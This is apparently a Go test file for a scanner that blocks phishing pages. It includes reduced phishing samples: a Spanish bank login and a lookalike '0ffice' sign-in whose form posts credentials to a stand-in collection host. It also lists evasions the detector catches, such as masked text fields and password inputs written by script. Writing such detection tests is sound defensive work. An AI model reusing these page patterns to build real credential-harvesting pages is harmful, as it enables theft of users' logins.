package abuse

import (
	"strings"
	"testing"
)

// The two pages the rules of 2026-09-28 missed, reduced to what matters: a
// bank login in Spanish, and a sign-in whose brand is spelled with zeros and
// whose form posts to another host. Both are a login and nothing else.
const (
	bankPage = `<!DOCTYPE html><html lang="es"><head><title>Banco Ejemplo | Banca en Línea</title>
<style>body{color:#222}</style></head><body><img src="data:image/png;base64,iVBORw0KGgo=">
<form action="#"><label>Usuario / Cliente</label><input type="text" name="u">
<label>Contrasena</label><input type="password" name="p"><button>Ingresar</button></form>
<a href="#">Olvido su clave</a><script>var a = 1;</script></body></html>`
	awayPage = `<html><head><title>Secure Portal Login</title></head><body>
<p>Sign in with 0ffice Email to open 0ne Drive.</p>
<form action="https://collect.example/6yff/tr43r.php" method="post">
<input type="email" name="cccc"><input type="password" name="pppp"><input type="submit"></form></body></html>`
)

func severityOf(r Result, id string) Severity {
	for _, h := range r.Hits {
		if h.Rule == id {
			return h.Severity
		}
	}
	return ""
}

func TestMissedPhishingPagesAreBlocked(t *testing.T) {
	for _, c := range []struct {
		name, page string
		rules      []string
	}{
		{"bank", bankPage, []string{"bank-login", "login-page", "password-field"}},
		{"away", awayPage, []string{"password-posts-away", "lookalike-login", "login-page", "password-field"}},
	} {
		r := scanString(t, "index.html", c.page)
		for _, id := range c.rules {
			if !hasHit(r, id) {
				t.Errorf("%s: rule %s did not fire; hits: %v", c.name, id, hitIDs(r))
			}
		}
		if !r.Blocks() {
			t.Errorf("%s: must block", c.name)
		}
	}
}

// The kit came as Latin-1: the accented letter is then no valid UTF-8.
func TestBankLoginInLatin1(t *testing.T) {
	latin1 := strings.ReplaceAll(bankPage, "í", "\xed")
	if r := scanString(t, "index.html", latin1); !hasHit(r, "bank-login") {
		t.Errorf("hits: %v", hitIDs(r))
	}
}

func TestLoginPage(t *testing.T) {
	login := `<form><input type="text"><input type="password"><button>Go</button></form>`
	prose := strings.Repeat("word ", loginMaxWords)
	for _, c := range []struct {
		name, path, page string
		want             bool
	}{
		{"a login and nothing else", "index.html", login, true},
		{"uppercase and unquoted", "index.html", `<FORM><INPUT><INPUT TYPE=PASSWORD></FORM>`, true},
		{"xhtml", "a.xhtml", login, true},
		{"words in scripts and styles do not count", "index.html", login + "<script>" + prose + "</script><style>" + prose + "</style>", true},
		{"an icon is not another page", "index.html", `<link rel="icon" href="favicon.ico">` + login, true},
		{"a link to nowhere is not another page", "index.html", login + `<a href="#">x</a><a href="javascript:void(0)">y</a><a href="https://other.example/">z</a><a href="/">h</a>`, true},
		{"a page with something to read", "index.html", login + prose, false},
		{"part of a site: links to another page", "login.html", login + `<a href="index.html">Home</a>`, false},
		{"part of a site: its stylesheet", "login.html", `<link rel="stylesheet" href="css/site.css">` + login, false},
		{"part of a site: its script", "login.html", login + `<script src="/app.js"></script>`, false},
		{"a tool with many fields", "index.html", login + `<input><input><input>`, false},
		{"no one to sign in", "index.html", `<input type="password">`, false},
		{"no password", "index.html", `<input type="text"><input type="email">`, false},
		{"a password field in a comment", "index.html", `<input><!-- <input type="password"> -->`, false},
		{"not markup", "app.js", login, false},
		{"not rendered", "notes.txt", login, false},
	} {
		if got := hasHit(scanString(t, c.path, c.page), "login-page"); got != c.want {
			t.Errorf("%s: login-page = %v, want %v", c.name, got, c.want)
		}
	}
}

func TestPasswordPostsAway(t *testing.T) {
	field := `<input type="password">`
	for _, c := range []struct {
		name, page string
		want       bool
	}{
		{"https", `<form action="https://x.example/a">` + field + `</form>`, true},
		{"spaces and case", `<form action=" HTTPS://x.example/a">` + field + `</form>`, true},
		{"no scheme", `<form action="//x.example/a">` + field + `</form>`, true},
		{"by a button", `<form action="/a">` + field + `<button formaction="https://x.example/a">Go</button></form>`, true},
		{"field outside, tied by id", `<form id="f" action="https://x.example/a"></form><input type="password" form="f">`, true},
		{"own address", `<form action="/a">` + field + `</form>`, false},
		{"another form", `<form action="https://x.example/search"><input></form><form>` + field + `</form>`, false},
	} {
		if got := hasHit(scanString(t, "index.html", c.page), "password-posts-away"); got != c.want {
			t.Errorf("%s: password-posts-away = %v, want %v", c.name, got, c.want)
		}
	}
	r := scanString(t, "index.html", awayPage)
	for _, h := range r.Hits {
		if h.Rule == "password-posts-away" && !strings.Contains(h.Excerpt, "collect.example") {
			t.Errorf("the excerpt must name the destination: %q", h.Excerpt)
		}
	}
}

// A page is analysed whole, whatever lies between its parts.
func TestPageFactsSpanChunks(t *testing.T) {
	img := `<img src="data:image/png;base64,` + strings.Repeat("A", 3*chunkSize) + `">`
	page := `<form action="https://x.example/a"><input type="text">` + img + `<input type="password"></form>`
	r := scanString(t, "index.html", page)
	if !hasHit(r, "login-page") || !hasHit(r, "password-posts-away") {
		t.Errorf("hits: %v", hitIDs(r))
	}
}

func TestPasswordFieldWarns(t *testing.T) {
	for name, c := range map[string]struct{ path, content string }{
		"markup":              {"index.html", `<input type="password">`},
		"built by a script":   {"assets/app.js", `h("input",{type:"password"})`},
		"masked text field":   {"index.html", `<style>.p{-webkit-text-security: disc}</style><input class="p">`},
		"written in entities": {"index.html", `<script>document.write("\x3cinput type=\x22password\x22>")</script>`},
	} {
		r := scanString(t, c.path, c.content)
		if severityOf(r, "password-field") != Warn || !r.Warns() {
			t.Errorf("%s: want a warning, hits %v", name, hitIDs(r))
		}
		if r.Blocks() {
			t.Errorf("%s: a password field alone must not block: %v", name, hitIDs(r))
		}
	}
	if r := scanString(t, "notes.txt", `type="password"`); r.Warns() {
		t.Error("a .txt is not a page that asks for anything")
	}
}

// The two rules about the shape of a page say nothing about a trusted site,
// and the hit carries that to whoever judges it.
func TestShapeRulesAreForUntrustedSites(t *testing.T) {
	r := scanString(t, "index.html", bankPage)
	for _, h := range r.Hits {
		if want := h.Rule == "login-page" || h.Rule == "password-field"; h.UntrustedOnly != want {
			t.Errorf("%s: UntrustedOnly = %v, want %v", h.Rule, h.UntrustedOnly, want)
		}
	}
}

func TestRulesFileKnowsPagePatternsAndWarn(t *testing.T) {
	rs, err := Parse([]byte(`{"rules":[
		{"id":"login-page","severity":"warn"},
		{"id":"mine","severity":"warn","all":["page:login"],"untrusted_only":true}]}`))
	if err != nil {
		t.Fatal(err)
	}
	s := rs.NewScan("index.html")
	s.Write([]byte(`<input><input type="password">`))
	r := s.Result()
	if severityOf(r, "login-page") != Warn || severityOf(r, "mine") != Warn {
		t.Errorf("hits %+v", r.Hits)
	}
	if _, err := Parse([]byte(`{"rules":[{"id":"x","severity":"block","all":["page:nonsense"]}]}`)); err == nil {
		t.Error("an unknown page pattern must be refused, not silently never match")
	}
}
